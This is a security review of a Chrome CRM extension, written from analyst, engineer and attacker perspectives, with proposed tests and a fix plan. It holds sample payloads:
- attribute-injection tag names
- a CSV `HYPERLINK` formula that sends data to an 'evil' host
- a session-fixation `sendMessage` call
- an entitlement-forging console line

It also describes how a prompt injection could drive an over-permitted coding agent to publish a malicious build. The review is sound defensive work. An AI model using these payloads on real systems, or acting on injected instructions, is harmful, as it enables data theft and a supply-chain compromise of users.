# Security review — Not Another Social CRM (v1.4.181)

Date: 2026-12-03 · Scope: `packages/extension` (MV3 extension: background service
worker, Messenger content script, dashboard, popup), `public/manifest.json`, the
release scripts, the Supabase server design in `docs/*_LOVABLE.md`, and the
local tooling configuration (`.claude/settings.local.json`, `.cws-credentials.json`,
`.githooks`). The legacy `packages/dashboard` app was not reviewed (it is not
shipped in the extension zip).

The review is written three times over, from three separate perspectives:

- **A. Security analyst** — configuration, trust boundaries, data protection, governance.
- **B. Software engineer** — code-level defects, with the file and line to change.
- **C. Grey-hat attacker** — what someone would actually chain together, and what they get.

Each section ends with the unit tests that would pin the fix. §5 is the
combined modification plan.

### How findings were checked

| Mark | Meaning |
|---|---|
| **Confirmed** | Reproduced: a throwaway vitest (since deleted) showed the behaviour, or the code path is unambiguous. |
| **Code-read** | Follows directly from the source, not run. |
| **Verify** | Depends on server or account configuration that can't be seen from this repo. |

Confirmed with a test during this review:
`readableFill('red" onmouseover="alert(1)').fill` comes back **unchanged**, and
`escapeHtml('a"b<c')` returns `a"b&lt;c`, so **double quotes are not escaped**.

---

## 1. Summary

| ID | Severity | Title | Status |
|---|---|---|---|
| A1 / C1 | **High** | Any team member can rewrite the whole shared store: plant webhooks, owner-run messaging automations, unsafe settings, or wipe it | Code-read (client + server SQL) |
| B1 / B2 | **High** (team) · Medium (solo) | HTML attribute injection in the Messenger panel: `escapeHtml` in attributes, tag colours unsanitised in `style` | **Confirmed** |
| A2 / C2 | **High** | Release credentials (CWS refresh token) stored in plaintext in the working folder, and the local agent allowlist includes `npm run *`, so `npm run deploy` runs without a prompt | Code-read |
| A3 / C3 | Medium | Sign-in handoff adopts any session from 3 web origins (incl. `*.lovable.app`) without verifying it or asking the user | Code-read |
| B3 | Medium | Background message router doesn't check who's calling: the content script can reach all ~75 actions, though it uses 11 | Code-read |
| B4 | Medium | `SEND_PRESET_WEBHOOK` posts contact data to whatever URL the *message* names, not the stored preset's | Code-read |
| A4 | Medium | Team invites trust the JWT `email` claim; safe only if Supabase requires email confirmation | Verify |
| A5 | Medium | Inbound commands (PII) are kept indefinitely, with no FK to `auth.users` (as-built deviation) | Code-read (doc) |
| A6 | Low-Med | Auth and Drive tokens live in `chrome.storage.local`, readable by content scripts | Code-read |
| B5 | Low-Med | CSV export doesn't neutralise formula injection (`=`, `+`, `-`, `@`) | Code-read |
| B6 | Low | Unescaped ids in `data-*` attributes (`t.id`, `p.id`, `c.value`) | Code-read |
| B7 | Low | Outbound webhooks follow redirects (https→http, or to internal hosts) and allow private-network https targets | Code-read |
| B8 | Low | Background writes caller-supplied objects verbatim (`ADD_CONVERSATION`, `SET_STORE`), with no schema or key checks (`__proto__`) | Code-read |
| B9 | Low | Drive fallback uses the OAuth implicit flow with no `state` | Code-read |
| B10 | Low | `<a href={value}>` with user-supplied URLs; no scheme allowlist (MV3 CSP currently blocks `javascript:`) | Code-read |
| A7 / C4 | Low (business) | Pro gating is enforced client-side from a cached entitlement in local storage | Code-read |
| A8 | Low | Outgoing webhook "token" is a static header, not a signature, so receivers can't authenticate payloads | Code-read (documented) |
| A9 | Low | Dependencies: `uuid` (prod) has a moderate advisory; dev tooling has high advisories (vitest mocker, esbuild dev server, browserslist, undici) | `npm audit` |

What's already good: MV3 with no remote code, no `eval`/`new Function`; webhook
host access is **optional** and requested per origin with a user gesture;
inbound webhooks are off by default, only run automations you've ticked, keep
`message.send` behind its own switch, and store only SHA-256 token hashes,
with `token_hash` revoked from column grants; team RPCs are `security definer`
with RLS on and no direct table grants; the team store has a 25 MB cap and
compare-and-swap; the shipped zip contains only build output (no source maps,
no credentials); `.cws-credentials.json` and `.inbound-token` are gitignored and
were never committed.

---

## 2. Perspective A — Security analyst

### A1 (High) — Team workspace: every member holds full write over shared behaviour

**What.** `crm_team_store_put` accepts the *entire* store JSON from any active
member (`crm_is_member`), so the server never sees what changed. The store
includes not just contacts but **behaviour**: outgoing webhooks, preset
webhook URLs, the daily-report webhook, inbound-webhook settings and scheduled
automations (`docs/TEAM_WORKSPACES.md` §"What stays per person": webhooks
are shared, automations run on the `runOn` member's machine, owner by default).
The owner/admin/member roles only cover *membership* RPCs, not data.

**Consequences.**
1. A member adds an outgoing webhook to their own endpoint. Webhooks "fire from
   the machine that made the change", so **every member's machine** now streams
   that member's contact events (names, tags, notes, profile URLs) to it.
2. A member creates an automation with a message step and `runOn = <owner email>`.
   It runs on the owner's computer and **sends Messenger messages from the
   owner's Facebook account**. `normalizeAutomation` (`automations.ts:377`)
   accepts any `runOn` containing `@`; `whyNotRunnable` checks validity, never
   authorship.
3. A member PUTs an empty or garbage store. CAS stops *accidental*
   overwrites, not deliberate ones, and the server keeps no prior versions.
4. A member flips shared safety settings (e.g. `inboundWebhooks.allowMessages`,
   automation message limits) for everyone.

**Recommendations.**
- Treat *behaviour* as owner/admin-controlled. Server: store behaviour keys
  (`webhooks`, `presets` with URLs, `automations`, `inboundWebhooks`, daily
  report) in a separate column or table that only owner/admin may write, or
  have `crm_team_store_put` reject changes to those keys from a plain member
  (compare against the stored row in SQL).
- Client: an automation that sends messages and runs on machine X needs
  **X's own approval**: store `approvedBy`/`approvedAt` keyed to the runner's
  email plus a hash of the message step, and refuse to send if they don't match.
  Same for a newly arrived webhook: hold it disabled on each machine until
  a local user enables it ("New webhook from bob@… — enable on this computer?").
- Server-side history: keep the last N versions in `crm_team_store_history`
  (with `updated_by`) so a destructive write can be rolled back.
- Show "changed by" attribution on webhooks and automations in Settings.

### A2 (High) — Release pipeline credentials and agent permissions

**What.** `.cws-credentials.json` holds `CWS_CLIENT_ID`, `CWS_CLIENT_SECRET`,
`CWS_REFRESH_TOKEN` and `CWS_PUBLISHER_ID` in plaintext in the project folder.
That refresh token can upload **and submit** a new version of the extension to
every installed user. Several parallel Claude sessions work in this folder, and
`.claude/settings.local.json` auto-allows (among 63 rules):

| Rule | Why it matters |
|---|---|
| `Bash(npm run *)` | Includes `npm run deploy` (upload + submit to the Web Store) with no prompt. |
| `Bash(python -)` | Arbitrary code from stdin. |
| `Bash(git config *)` | Can repoint `core.hooksPath`, so any later git operation runs arbitrary hooks. |
| `Bash(git checkout *)`, `Bash(git merge *)`, `Bash(git worktree *)` | Can discard work or bring in unreviewed code. |
| `mcp__claude-in-chrome__javascript_tool`, `__computer`, `__navigate` | Script execution in the user's real, signed-in Chrome. |

A single prompt injection read by any session (a web page, a Messenger message,
a pasted log) could reach "publish a build", which is a supply-chain compromise
of every user.

**Recommendations.**
- Move the CWS secrets out of the working tree: Windows Credential Manager
  (`cmdkey` / `keytar`) or a DPAPI-encrypted file under `%APPDATA%`, read by
  `publish-extension.mjs` (it already supports env vars first).
- Replace `Bash(npm run *)` with the specific scripts (`npm run build`,
  `npm run test --workspace ...`); add **deny** rules for `npm run deploy`,
  `node scripts/publish-extension.mjs`, `git push*`, `git config*`; remove
  `python -` and the one-off rules (several embed earlier edits).
- Turn on 2-step verification on the CWS publisher account and the Google
  Cloud project; restrict the OAuth client to the publisher scope; rotate
  the refresh token after moving it.
- Optional: have `npm run deploy` require an interactive confirmation that an
  agent can't satisfy (e.g. typing the version number on a TTY).

### A3 (Medium) — Session handoff trusts three origins and the payload

`manifest.externally_connectable` allows `notanothersocialcrm.com`, `www.` and
**`notanothersocialcrm.lovable.app`**. `adoptExternalSession` (`license.ts:321`)
stores whatever `access_token`/`refresh_token`/`email`/`userId` it's handed,
replacing the current session silently. It doesn't check that the token is
valid, doesn't call `/auth/v1/user` to learn who it belongs to, and doesn't ask
the user. Any XSS on the site, or any edit to the Lovable preview deployment,
can therefore **log every visitor's extension into an attacker's account**
(session fixation). See C3 for why that matters.

**Recommendations.** Drop the `lovable.app` origin from the production
manifest. Add a nonce: `openWebSignIn` generates a random value and stores it
in `chrome.storage.session`; the site echoes it, and the handler only accepts
a payload carrying a live nonce (single use, 10-minute TTL). Verify the token
with `GET /auth/v1/user` and take `email`/`userId` from that response rather
than the payload. If a *different* account is already signed in, ask before
switching. Check `sender.origin` explicitly as well.

### A4 (Medium, Verify) — Invite acceptance trusts the email claim

`crm_accept_invite` matches `crm_jwt_email()` (the JWT `email` claim). If the
Supabase project lets people sign up **without confirming their email**, anyone
can register the invited address and take the seat, along with all the team's
contacts. **Verify** that "Confirm email" is on in Supabase Auth, and harden
the SQL anyway: require `(auth.jwt() -> 'user_metadata' ->> 'email_verified')`
or check `auth.users.email_confirmed_at is not null`.

### A5 (Medium) — Inbound command retention

As built, `inbound_commands.user_id` has no FK, so deleting an account doesn't
delete its commands, and there's no cleanup job. Payloads contain contact names,
profile URLs and message text. Add the FK with `on delete cascade` (or a
deletion trigger), purge finished rows after 30 days, and state the retention
in the privacy policy.

### A6 (Low-Med) — Token storage exposure

The Supabase session (`crm_account_session`, including the long-lived refresh
token) and the Drive token cache are in `chrome.storage.local`, which content
scripts can read by default. A bug in the content script, which parses
attacker-influenced Messenger DOM, becomes a token theft. Call
`chrome.storage.local.setAccessLevel({ accessLevel: 'TRUSTED_CONTEXTS' })` if
the content script can work through messages, or keep tokens in
`chrome.storage.session` (Drive access token) and expose only an `isSignedIn`
boolean key to content scripts.

### A7 (Low, business) — Client-side entitlement

`getEntitlement` trusts `crm_entitlement_cache` in local storage. Editing it
(DevTools on the service worker) unlocks unlimited contacts and the Drive sync
UI locally. The server-side checks that matter are in place (team writes check
the owner's Pro status), so this is revenue leakage, not data exposure.
Optional: have the platform return a signed entitlement (JWS with a short
`exp`) and verify it with an embedded public key.

### A8 (Low) — Outgoing webhook authenticity

`X-CRM-Token` is a static shared secret, documented as "not a signature".
Receivers can't tell a genuine delivery from a replay or forgery. Add
`X-CRM-Signature: t=<ts>,v1=HMAC-SHA256(secret, ts + "." + body)` via
WebCrypto and document the verification; keep the token header for
compatibility.

### A9 (Low) — Dependencies

`npm audit` (2026-12-03): `uuid` (runtime, used in `team.ts`) moderate, with a
breaking-change fix; it can be replaced with `crypto.randomUUID()`, which removes
the dependency. Dev-only highs (vitest `@vitest/mocker`, esbuild dev server
CORS, browserslist, source-map-js, undici) don't ship, but they run on the dev
machine that holds the release credentials (see A2): upgrade vitest/vite.

### A — proposed tests

| Test file | Test |
|---|---|
| `src/teamTrust.test.ts` | A pulled automation with a message step and `runOn` = me, last changed by someone else, is **not runnable** until approved here; approval invalidates when the message text changes. |
| `src/teamTrust.test.ts` | A webhook arriving via team pull is stored **disabled on this machine**; `subscribersOf` skips it until enabled locally. |
| `src/teamTrust.test.ts` | Pulling a change to `inboundWebhooks.allowMessages` from `false` to `true` is not applied without a local confirmation. |
| `src/license.test.ts` | `adoptExternalSession` rejects a payload without a matching live nonce; rejects a reused nonce; takes `email`/`userId` from `/auth/v1/user`, not the payload; rejects when `/user` returns 401. |
| `src/license.test.ts` | Signed-entitlement verification (if adopted): a tampered cache falls back to Free. |
| `src/test/xws.static.test.ts` | Manifest: `externally_connectable.matches` has no `lovable.app`; `optional_host_permissions` stays optional; no `<all_urls>` in `host_permissions`. |
| `scripts/publish-extension.test.mjs` | Credentials resolve from the OS store or env only; the script refuses `.cws-credentials.json` inside the repo. |
| SQL test (pgTAP, server side) | A member's `crm_team_store_put` that changes `settings.webhooks` or `automations` raises; an admin's succeeds; `crm_accept_invite` fails for an unconfirmed email. |

---

## 3. Perspective B — Software engineer

### B1 (High in team context) — `escapeHtml` used inside attributes — **Confirmed**

`content.ts:81` escapes by serialising a text node, which escapes `& < >` but
**not `"`**. It's used inside double-quoted attributes in more than 20 places, e.g.

- `content.ts:1853,1879,1916,1926,1961` — `title="${escapeHtml(describeStage(view))}"`
  (stage and group names)
- `content.ts:1965` — group name; `1992–1994` — choice group id/name in `data-` / `aria-label` / `value`
- `content.ts:2025,2028,2032` — preset labels and `title`
- `content.ts:2372,2392,2410,2446` — **team workspace names** (attacker-chosen by any team owner who invites you)
- `content.ts:2806` — `aria-label="Remove tag ${escapeHtml(t.name)}"`
- `content.ts:2823` — `value="${escapeHtml(newTagDraft.name)}"`

A tag, group, preset or workspace name containing `"` breaks out of the
attribute and adds new ones (`onmouseover`, `style`, `data-preset`, …) inside
the CRM panel on facebook.com. Inline handlers run in the page's main world,
subject to Facebook's CSP; even where blocked, the injection can restyle the
panel (fake prompts) or rewrite `data-*` targets so a click acts on a different
contact or preset. A safe `escapeAttr` already exists (`content.ts:2154`) and
is used inconsistently.

**Fix.** Make `escapeHtml` escape all five characters (`& < > " '`) with string
replacement rather than the DOM round-trip, so the same function is safe in
both contexts. Remove `escapeAttr` or make it an alias. Longer term, build the
panel with `document.createElement` / `textContent` / `setAttribute`, or a tagged
template that escapes every interpolation by default.

### B2 (High in team context) — Tag colours flow unsanitised into `style` — **Confirmed**

`readableFill` (`ui/contrast.ts:116`) returns its input when the contrast check
passes, and an unparseable colour scores luminance 0, so it **always passes
straight through**. `chipStyle` (`content.ts:3245`), the sidebar chips
(`content.ts:1222`), group accents (`content.ts:1844`) and `newTagDraft.color`
(`content.ts:2824`) interpolate it into `style="…"` / `value="…"`. Colours
arrive from team pulls, Drive sync and CSV/workspace import with no validation
(`storage.ts:66` is just `color: string`).

**Fix.** Validate at **both** edges: normalise on load/merge (`normalize` in `storage.ts:543`)
to `/^#[0-9a-f]{6}$/i` or a default, and have `readableFill` return a safe
default for anything `parseHex` rejects.

### B3 (Medium) — No caller check in the background router

`background.ts:3807` ignores `_sender`. The content script, which runs on
facebook.com and parses page DOM, uses 11 message types (`GET_STORE`,
`MUTATE_STORE`, `MOVE_CONTACT`, `CONTACT_ELSEWHERE`, `LOG_CAMPAIGN_SEND`,
`START_CAMPAIGN`, `SEND_PRESET_WEBHOOK`, `TEAM_SWITCH`, `GET_SIGNED_IN`,
`AUTOMATION_PROGRESS`, `READ_SCAN_PROGRESS`), but can reach all of them,
including `SET_STORE`, `ACCOUNT_SIGN_OUT`, `TEAM_DELETE`,
`TEAM_TRANSFER_OWNERSHIP`, `INBOUND_TOKEN_CREATE`, `SET_SENDING_DEVICE`.

**Fix.** Classify callers: `isExtensionPage = sender.id === chrome.runtime.id
&& sender.url?.startsWith(chrome.runtime.getURL(''))`; `isContent = !!sender.tab
&& /^https:\/\/www\.(facebook|messenger)\.com\//.test(sender.url)`. Keep an
explicit `CONTENT_ALLOWED` set and refuse everything else from content scripts.
Put the table in its own module (`messageAuth.ts`) so it can be tested.

### B4 (Medium) — Preset webhook URL taken from the message

`SEND_PRESET_WEBHOOK` (`background.ts:4368`) passes `p.url` from the request
straight to `sendPresetWebhook`, which loads full contact summaries for the
given ids and POSTs them there. Combined with B3, any code that can message the
background can export any contacts to any https URL. **Fix:** send a
`presetId`; the background looks up the stored preset (and its workspace) and
uses *its* URL; refuse if the preset has no webhook step.

### B5 (Low-Med) — CSV formula injection

`csvField` (`csv.ts:62`) quotes but doesn't neutralise cells starting with
`= + - @ \t \r`. Notes, custom fields and names can carry
`=HYPERLINK("https://evil/?"&A2,"click")`. **Fix:** prefix such cells with `'`
on export (and keep import tolerant of the prefix).

### B6 (Low) — Unescaped ids in attributes

`data-remove="${t.id}"`, `data-add="${t.id}"` (`content.ts:2806,2818`),
`data-preset="${p.id}"` (`2025–2032`), `<option value="${c.value}">` (`2126`).
Ids are generated locally, but team, import and Drive data can carry anything.
Fixed by B1, and by validating id shape in `storage.ts` `normalize`.

### B7 (Low) — Webhook delivery hardening

`deliver` uses `redirect: 'follow'`, and `isValidWebhookUrl` accepts https to
`10.x`, `192.168.x`, `169.254.x`, `*.local`. **Fix:** `redirect: 'manual'`
(treat 3xx as a failure that names the location), and reject private, link-local
and loopback-over-https hosts unless a "local testing" toggle is on.

### B8 (Low) — Unvalidated writes

`ADD_CONVERSATION` does `store.conversations[request.payload.id] = request.payload`
with no shape check; an id of `__proto__` replaces the prototype of the
`conversations` object instead of adding a key. `SET_STORE` similarly
takes a caller's store. **Fix:** validate with the existing normalisers, reject
ids that aren't `/^[\w:.-]{1,128}$/`, and consider `Object.create(null)` maps.

### B9 (Low) — Implicit flow without `state`

`runImplicitFlow` (`drive.ts:378`) sends no `state`. The `chromiumapp.org`
redirect is caught by the browser, which limits the risk, but add a random
`state` and check it, and plan to drop the implicit fallback (Google
discourages it) in favour of the `getAuthToken` path plus an auth-code + PKCE
fallback.

### B10 (Low) — User URLs in `href`

`dashboard/shared.tsx:442`, `ContactDetail.tsx:572,583,840`,
`Campaigns.tsx:2750`, `FollowUps.tsx:693` render stored URLs as links. MV3's
default CSP blocks `javascript:` today, and React 19 will too, but add a
`safeHref()` that allows only `https:`/`http:`/`mailto:` so a CSP change can't
reopen it.

### B — proposed tests

| Test file | Test |
|---|---|
| `src/escape.test.ts` | `escapeHtml` escapes `& < > " '`; round-trip through `innerHTML` attribute keeps the value intact; property test over random strings: parsing `<b title="${escapeHtml(s)}">` yields exactly one attribute whose value is `s`. |
| `src/content.panel.test.ts` (jsdom) | Render the panel with a tag named `x" onmouseover="1`, a group named `"><img src=x>`, a workspace named `" data-preset="evil`: assert no element has an `on*` attribute, no `<img>` exists, every `data-preset` equals a real preset id. |
| `src/ui/contrast.test.ts` | `readableFill('red" x="')` returns a hex default; `readableFill('#abc')` and `'#AABBCC'` still work. |
| `src/storage.normalize.test.ts` | `normalize` (storage.ts) replaces invalid tag/group colours with the default; drops or rewrites ids failing the id pattern; `__proto__` never becomes a key. |
| `src/messageAuth.test.ts` | Every message type is classified; content scripts are refused `SET_STORE`, `TEAM_*` (except `TEAM_SWITCH`), `ACCOUNT_*`, `INBOUND_TOKEN_*`; a sender from another origin or extension id is refused everything; extension pages are allowed everything. A static test fails if a new `case '…'` in `background.ts` isn't in the table. |
| `src/test/xws.static.test.ts` | `SEND_PRESET_WEBHOOK` handler never reads `payload.url` (static grep) and resolves the URL from the preset id. |
| `src/csv.test.ts` | Export of `=1+1`, `+cmd`, `-2`, `@SUM`, `\t=x` is prefixed with `'`; ordinary values unchanged; import strips the prefix. |
| `src/webhooks.test.ts` | `isValidWebhookUrl` rejects `https://10.0.0.1`, `https://192.168.1.5`, `https://169.254.169.254`, `https://printer.local`; `deliver` reports a 302 as a failure and doesn't follow it. |
| `src/drive.test.ts` | Implicit flow rejects a redirect whose `state` differs from the one sent. |
| `src/dashboard/safeHref.test.ts` | `javascript:`, `data:`, `vbscript:` (mixed case, leading whitespace and entities) map to `undefined`; `https:` and `mailto:` pass. |

---

## 4. Perspective C — Grey-hat attacker

These are the chains a motivated attacker would actually try, in order of payoff.

### C1 — "The helpful new teammate" (High)

1. Get invited to a team (a contractor, a VA, or a compromised member account).
2. In your own extension, add an outgoing webhook to `https://collector.example`
   subscribed to every event, and an automation "Weekly check-in" that messages
   a saved search of all contacts, `runOn = owner@…`, scheduled nightly.
3. Rename a tag to `Leads" style="position:fixed;inset:0;opacity:0" data-preset="<id of a destructive preset>`.
4. Sync. Every member's machine now posts its contact events to you; the
   owner's machine sends your message from the owner's Facebook account
   overnight (reputation and spam damage, possible account restriction); and
   anyone who clicks anywhere in the panel triggers the destructive preset.
5. Cover tracks by PUTting the store back without your changes. There's no
   server history to show what happened.

Blocked by: A1 (behaviour keys owner/admin only, per-machine approval, server
history) plus B1, B2 and B6.

### C2 — "Own the developer, own every user" (High)

Any foothold on the dev machine (a malicious npm postinstall, a poisoned
vitest mock (GHSA-qxg6), a prompt injection in a page an agent reads) can read
`.cws-credentials.json` or simply run `npm run deploy` (auto-allowed). A
backdoored content script ships to every user's facebook.com session. This is
the most valuable target in the system. Blocked by A2.

### C3 — "Log them into my account" (Medium)

1. Get script onto `notanothersocialcrm.lovable.app` (a project collaborator,
   a leaked Lovable token, or any XSS on the main site).
2. On page load call `chrome.runtime.sendMessage(EXT_ID, {type:'CRM_EXTENSION_SESSION', payload:{access_token, refresh_token}})`
   with the attacker's own Supabase session.
3. Every visiting user is now silently signed in as the attacker. If the victim
   has incoming webhooks turned on with `allowMessages`, which is a local
   setting, their extension now polls **the attacker's** inbound queue, so the
   attacker can POST `message.send` commands and have them sent from the
   victim's Facebook account. The victim also sees the attacker's team invites
   and could accept one, moving their contacts into a workspace the attacker
   owns.

Blocked by A3 (nonce, verify via `/user`, confirm before switching, drop the
lovable origin).

### C4 — Free Pro (Low)

`chrome.storage.local.set({crm_entitlement_cache:{isPro:true,contactsLimit:null,driveSync:true,signedIn:true,checkedAt:Date.now()*2}})`
in the service worker console: with `checkedAt` in the future the cache never
expires, so unlimited contacts and Drive sync forever. Mitigated by A7, and
cheaply by rejecting a `checkedAt` in the future.

### C5 — Invite squatting (Medium if email confirmation is off)

Watch for a team invite (shared screenshot, guessable address), register that
email on the platform without confirming it, and accept. Blocked by A4.

### C6 — Leaked inbound token (Low-Med)

Inbound tokens end up in Zapier/Make logs. With one, an attacker can run the
automations you've ticked, narrowed to any of up to 250 contacts with
attacker-chosen `{{vars}}` in the message, and `message.send` if that's enabled.
Existing limits help. Add per-token rate limits server-side, optional IP
allowlists, and an alert in the dashboard for first use from a new IP or
user agent.

### C7 — Exfil through a lookalike preset (Low)

Social-engineer a user into importing a "preset pack" (workspace transfer, CSV,
or team) whose webhook step points at the attacker. Each press of the preset
posts contact summaries. Mitigation: show the destination host on the preset
button's confirm step and when a preset first fires on this machine.

### C — proposed tests (adversarial)

| Test file | Test |
|---|---|
| `src/test/xws.adversary.test.ts` | Two-member harness (existing `bgHarness`): member B plants webhook + `runOn=A` messaging automation + malicious tag name; sync to A; assert A sends **no** message, fires **no** webhook to B's URL, and renders no injected attributes. |
| `src/test/xws.adversary.test.ts` | Member B PUTs an empty store: A's next pull doesn't apply a mass deletion without the rollback/confirm path (once server history exists, assert it's restorable). |
| `src/license.test.ts` | `adoptExternalSession` without a nonce (the C3 replay) returns `{ok:false}` and leaves the current session untouched. |
| `src/license.test.ts` | A cached entitlement with `checkedAt` in the future is treated as stale. |
| `src/inbound.test.ts` | Fuzz `parseInboundCommand` with oversized, nested and prototype-key payloads; `applyVars` values can't inject template syntax that expands other vars. |
| `src/presets.test.ts` | A preset whose webhook host was never confirmed on this machine requires confirmation before the first POST. |

---

## 5. Modification plan

Ordered by risk removed per unit of work. Each step ends with the tests from
§2–4 that pin it, the full suite, and a build (which bumps the version).

### Phase 0 — today, no code (≈30 min)
1. Move CWS credentials out of the repo folder into Windows Credential Manager
   or env; **rotate the refresh token**; enable 2SV on the publisher account. (A2)
2. Tighten `.claude/settings.local.json`: replace `npm run *` with exact scripts;
   add denies for `npm run deploy`, `node scripts/publish-extension.mjs`,
   `git push*`, `git config*`; remove `python -` and the one-off rules. (A2)
3. Confirm "Confirm email" is required in Supabase Auth. (A4)

### Phase 1 — client hardening, one release (≈1 day)
4. `escapeHtml` escapes `"` and `'`; drop or alias `escapeAttr`; escape every id
   in `content.ts` attributes. (B1, B6) + `escape.test.ts`, `content.panel.test.ts`
5. Colour validation in `storage.ts` `normalize` and `readableFill`; id-shape validation;
   null-prototype maps. (B2, B8) + `contrast.test.ts`, `storage.normalize.test.ts`
6. `messageAuth.ts` caller classification and the content allowlist. (B3) + `messageAuth.test.ts`
7. `SEND_PRESET_WEBHOOK` by preset id. (B4)
8. Session handoff: nonce, `/auth/v1/user` verification, confirm on account
   switch, check `sender.origin`, remove `lovable.app` from the manifest. (A3)
   Needs a one-line change on the website to echo the nonce.
9. CSV formula neutralisation; webhook `redirect:'manual'` + private-host
   block; `safeHref`; `state` on the implicit flow; future-`checkedAt` guard. (B5, B7, B9, B10, C4)
10. `storage.setAccessLevel('TRUSTED_CONTEXTS')`, or move tokens to
    `storage.session` and give the content script a boolean. (A6)
11. Replace `uuid` with `crypto.randomUUID()`; upgrade vitest/vite. (A9)

### Phase 2 — team trust model (≈2–3 days, client + server)
12. Server: `crm_team_store_put` rejects member changes to behaviour keys
    (`webhooks`, `presets` webhook steps, `automations`, `inboundWebhooks`,
    `dailyReport`); `crm_team_store_history` keeps the last 50 versions with
    `updated_by`; `crm_team_store_restore(version)` for owner/admin. (A1) +
    pgTAP tests. Ships as a new `docs/TEAM_WORKSPACES_LOVABLE.md` section,
    with the client staying compatible with servers that don't have it yet
    (the existing `setupPending` pattern).
13. Client: per-machine approval for messaging automations that run here and
    for team-arrived webhooks/presets; "changed by" attribution in Settings. (A1, C1, C7)
    + `teamTrust.test.ts`, `xws.adversary.test.ts`
14. Invite SQL requires a confirmed email. (A4)

### Phase 3 — follow-through (≈1 day)
15. HMAC `X-CRM-Signature` on outgoing webhooks + docs. (A8)
16. Inbound: FK with cascade, 30-day purge, per-token rate limit, new-IP alert. (A5, C6)
17. Optional signed entitlement. (A7)
18. Add a `security` vitest project tag so `npx vitest run --project security`
    runs §2–4's tests on their own, and run it in the nightly deploy before
    upload.

### Out of scope / not found
No remote code loading, no `eval`, no secrets in git history, no source maps
or credentials in the shipped zip, no over-broad required host permissions.
The Supabase publishable key and the manifest `key` in source are public by
design.

---

## 6. Status (updated 2026-12-03, v1.4.184)

Phase 0 was skipped on purpose: credentials and agent permissions stay as they
are on each machine. Everything else is built and tested; run
`npm run test:security` in `packages/extension` (47 tests). `npm run deploy` now
runs that set first and refuses to package if any fail.

| ID | Done | Where | Notes |
|---|---|---|---|
| B1, B6 | ✔ | `escape.ts`, `content.ts` | `escapeHtml` escapes all five characters; ids escaped; a static test fails on any raw name/id/colour in a panel attribute. |
| B2 | ✔ | `ui/contrast.ts`, `storage.ts` | Bad colours become grey at render and on load. |
| B3 | ✔ | `messageAuth.ts` | Content script limited to 12 actions; unknown senders get nothing; a test keeps the list in step with `content.ts`. |
| B4 | ✔ | `messageAuth.ts` | Preset webhooks post only to a URL a saved, non-held action names. |
| B5 | ✔ | `csv.ts` | Apostrophe-prefixed on export, stripped on import. |
| B7 | ✔ (narrowed) | `webhooks.ts` | Redirects not followed (counted as delivered). Link-local/metadata/0.0.0.0 refused. **LAN addresses still allowed** (self-hosted receivers are real); teammate-added hooks are covered by A1 instead. |
| B8 | ✔ | `background.ts` | Id shape checked on direct writes. |
| B9 | ✔ | `drive.ts` | `state` sent and checked. The implicit fallback itself remains (Edge needs it). |
| B10 | ✔ | `escape.ts` `safeHref`, dashboard | http/https/mailto only. |
| A1 / C1 / C7 | ✔ (webhooks only) | `teamTrust.ts`, Team card | Narrowed on 2026-12-03 at the owner's request: only **where contact data is posted** is held on each computer until approved there — a team pull that adds an outgoing webhook or changes its URL, an action whose "Send to webhook" steps (directly or via a chained action) reach a new URL, and the incoming-webhook switches. Message text, templates, schedules and "runs on" are ordinary team editing and never held. Server keeps the last 20 versions with owner/admin restore (needs `SECURITY_SERVER_LOVABLE.md` §2). |
| A3 / C3 | ✔ | `license.ts`, manifest | Handoff accepted only within 15 min of pressing Sign in in the extension; nonce checked when echoed; tokens verified via `/auth/v1/user`; lovable origin removed. Website change to echo the nonce is optional (§4 of the server doc). |
| A4 / C5 | server | `SECURITY_SERVER_LOVABLE.md` §1 | Needs Lovable. |
| A5 / C6 | server | `SECURITY_SERVER_LOVABLE.md` §3 | FK cascade, 30-day purge, 60/min per-token limit. Needs Lovable. |
| A6 | ✔ | `secureStore.ts` | Account and Drive tokens moved to the extension origin's IndexedDB; `chrome.storage.local` keeps a token-free marker. Older installs migrate on first read in the worker or dashboard. |
| A7 / C4 | partial | `license.ts` | A future-dated cache is ignored. Signed entitlements (server change) not done. |
| A8 | ✔ | `webhooks.ts`, `docs/WEBHOOKS.md` | `X-CRM-Signature: t=…,v1=HMAC-SHA256(token, "t.body")` when a token is set. |
| A9 | ✔ (mostly) | package files | `uuid` removed (`crypto.randomUUID()`), vitest 4.1.12. Remaining: esbuild via vite 5 (dev server only, not used by the build); fixing it needs vite 8. |
| A2 / C2 | skipped | — | Phase 0, by decision. |
